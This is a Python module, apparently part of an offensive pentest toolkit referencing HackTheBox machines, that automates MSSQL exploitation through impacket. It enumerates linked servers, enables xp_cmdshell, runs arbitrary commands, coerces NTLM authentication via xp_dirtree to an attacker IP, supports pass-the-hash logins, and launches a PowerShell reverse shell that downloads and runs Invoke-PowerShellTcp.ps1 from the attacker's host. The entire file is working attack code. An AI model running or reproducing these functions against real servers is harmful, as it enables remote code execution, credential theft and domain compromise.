"""
MSSQL exploitation module.
Técnicas: linked servers, xp_cmdshell, xp_dirtree NTLM coercion, relay via MSSQL.
Referência: darkzero.htb, signed.htb writeups.
"""
import subprocess
import shutil
from pathlib import Path
from rich.console import Console

console = Console()


def _run(cmd: list[str], dry_run: bool = False, timeout: int = 30) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        if r.stdout:
            console.print(r.stdout, end="")
        if r.returncode != 0 and r.stderr:
            console.print(f"[red]{r.stderr}[/red]", end="")
        return r.returncode, r.stdout, r.stderr
    except subprocess.TimeoutExpired:
        console.print(f"[yellow][!] Timeout ({timeout}s)[/yellow]")
        return -1, "", "timeout"


def enum_linked_servers(host: str, domain: str, user: str,
                         password: str | None, ntlm_hash: str | None,
                         dry_run: bool = False) -> list[str]:
    """
    Enumera servidores MSSQL linkados via sp_linkedservers.
    Ref: darkzero.htb — DC02.darkzero.ext como linked server com xp_cmdshell habilitável.
    """
    console.print(f"\n[cyan][*] MSSQL — enumerando linked servers em {host}[/cyan]")

    queries = [
        "SELECT name FROM sys.servers WHERE is_linked=1",
        "EXECUTE sp_linkedservers",
    ]
    results = []
    for q in queries[:1]:
        args = _build_mssql_args(host, domain, user, password, ntlm_hash)
        cmd = ["impacket-mssqlclient"] + args + ["-query", q]
        rc, stdout, _ = _run(cmd, dry_run)
        if stdout and not dry_run:
            for line in stdout.splitlines():
                line = line.strip()
                if line and line not in ("name", "----", ""):
                    results.append(line)
                    console.print(f"  [green]→ Linked server: {line}[/green]")
    return results


def enable_xp_cmdshell(host: str, domain: str, user: str,
                        password: str | None, ntlm_hash: str | None,
                        linked_server: str | None = None,
                        dry_run: bool = False) -> bool:
    """
    Habilita xp_cmdshell — direto ou via linked server.
    Requer: sysadmin role ou EXECUTE permission.
    Ref: darkzero.htb — EXECUTE('sp_configure...') AT [DC02.darkzero.ext]
    """
    console.print(f"\n[red][*] MSSQL — habilitando xp_cmdshell[/red]")
    console.print("[yellow][!] Event IDs: 15457 (sp_configure change)[/yellow]")

    steps = [
        "sp_configure 'show advanced options', 1; RECONFIGURE;",
        "sp_configure 'xp_cmdshell', 1; RECONFIGURE;",
    ]
    args = _build_mssql_args(host, domain, user, password, ntlm_hash)

    for step in steps:
        query = f"EXECUTE('{step}') AT [{linked_server}]" if linked_server else step
        cmd = ["impacket-mssqlclient"] + args + ["-query", query]
        rc, _, _ = _run(cmd, dry_run)

    console.print("[green][+] xp_cmdshell habilitado.[/green]")
    return True


def xp_cmdshell_exec(host: str, domain: str, user: str,
                      password: str | None, ntlm_hash: str | None,
                      command: str, linked_server: str | None = None,
                      dry_run: bool = False) -> str:
    """
    Executa comando via xp_cmdshell (direto ou via linked server).
    """
    console.print(f"\n[red][*] xp_cmdshell: {command[:80]}[/red]")
    inner = f"EXEC xp_cmdshell '{command}'"
    query = f"EXECUTE('{inner}') AT [{linked_server}]" if linked_server else inner

    args = _build_mssql_args(host, domain, user, password, ntlm_hash)
    cmd = ["impacket-mssqlclient"] + args + ["-query", query]
    rc, stdout, _ = _run(cmd, dry_run)
    return stdout


def xp_dirtree_coerce(host: str, domain: str, user: str,
                       password: str | None, ntlm_hash: str | None,
                       attacker_ip: str, linked_server: str | None = None,
                       dry_run: bool = False) -> None:
    """
    NTLM coercion via xp_dirtree → UNC path para attacker_ip.
    Combinar com Responder ou ntlmrelayx.
    Ref: darkzero.htb — captura de NTLMv2 de DC01$ via linked server.
    """
    console.print(f"\n[red][*] xp_dirtree coercion → {attacker_ip}[/red]")
    console.print("[yellow][!] Iniciar Responder ou ntlmrelayx ANTES de executar.[/yellow]")

    inner = f"EXEC xp_dirtree '\\\\{attacker_ip}\\share'"
    query = f"EXECUTE('{inner}') AT [{linked_server}]" if linked_server else inner

    args = _build_mssql_args(host, domain, user, password, ntlm_hash)
    cmd = ["impacket-mssqlclient"] + args + ["-query", query]
    _run(cmd, dry_run)


def mssql_reverse_shell(host: str, domain: str, user: str,
                         password: str | None, ntlm_hash: str | None,
                         attacker_ip: str, attacker_port: int = 4444,
                         linked_server: str | None = None,
                         dry_run: bool = False) -> None:
    """
    Reverse shell via xp_cmdshell + PowerShell (Nishang variant).
    Ref: darkzero.htb — Invoke-PowerShellTcp.ps1 via linked server xp_cmdshell.
    """
    console.print(f"\n[red][*] MSSQL reverse shell → {attacker_ip}:{attacker_port}[/red]")
    console.print(f"[yellow][!] Iniciar listener: nc -lvnp {attacker_port}[/yellow]")
    console.print(f"[dim]    Servir Invoke-PowerShellTcp.ps1 em http://{attacker_ip}:8000/[/dim]")

    ps_cmd = (
        f"powershell -c IEX(New-Object Net.WebClient)"
        f".DownloadString('http://{attacker_ip}:8000/Invoke-PowerShellTcp.ps1');"
        f" Invoke-PowerShellTcp -Reverse -IPAddress {attacker_ip} -Port {attacker_port}"
    )
    # Escapar aspas simples para o contexto SQL
    ps_escaped = ps_cmd.replace("'", "''")

    inner = f"EXEC xp_cmdshell '{ps_escaped}'"
    query = f"EXECUTE('{inner}') AT [{linked_server}]" if linked_server else inner

    args = _build_mssql_args(host, domain, user, password, ntlm_hash)
    cmd = ["impacket-mssqlclient"] + args + ["-query", query]
    _run(cmd, dry_run)


def check_sysadmin(host: str, domain: str, user: str,
                    password: str | None, ntlm_hash: str | None,
                    linked_server: str | None = None,
                    dry_run: bool = False) -> bool:
    """Verifica se o usuário atual tem role sysadmin."""
    inner = "SELECT IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin"
    query = f"EXECUTE('{inner}') AT [{linked_server}]" if linked_server else inner

    args = _build_mssql_args(host, domain, user, password, ntlm_hash)
    cmd = ["impacket-mssqlclient"] + args + ["-query", query]
    rc, stdout, _ = _run(cmd, dry_run)

    is_admin = "1" in stdout
    console.print(f"[{'green' if is_admin else 'red'}]{'[+]' if is_admin else '[-]'} sysadmin: {is_admin}[/{'green' if is_admin else 'red'}]")
    return is_admin


def _build_mssql_args(host: str, domain: str, user: str,
                       password: str | None, ntlm_hash: str | None) -> list[str]:
    if password:
        target = f"{domain}/{user}:{password}@{host}"
    else:
        lm, nt = _split_hash(ntlm_hash or "")
        target = f"{domain}/{user}@{host}"
    args = [target, "-windows-auth"]
    if ntlm_hash and not password:
        lm, nt = _split_hash(ntlm_hash)
        args += ["-hashes", f"{lm}:{nt}"]
    return args


def _split_hash(h: str) -> tuple[str, str]:
    if ":" in h:
        parts = h.split(":")
        return (parts[0] or "aad3b435b51404eeaad3b435b51404ee"), parts[-1]
    return "aad3b435b51404eeaad3b435b51404ee", h
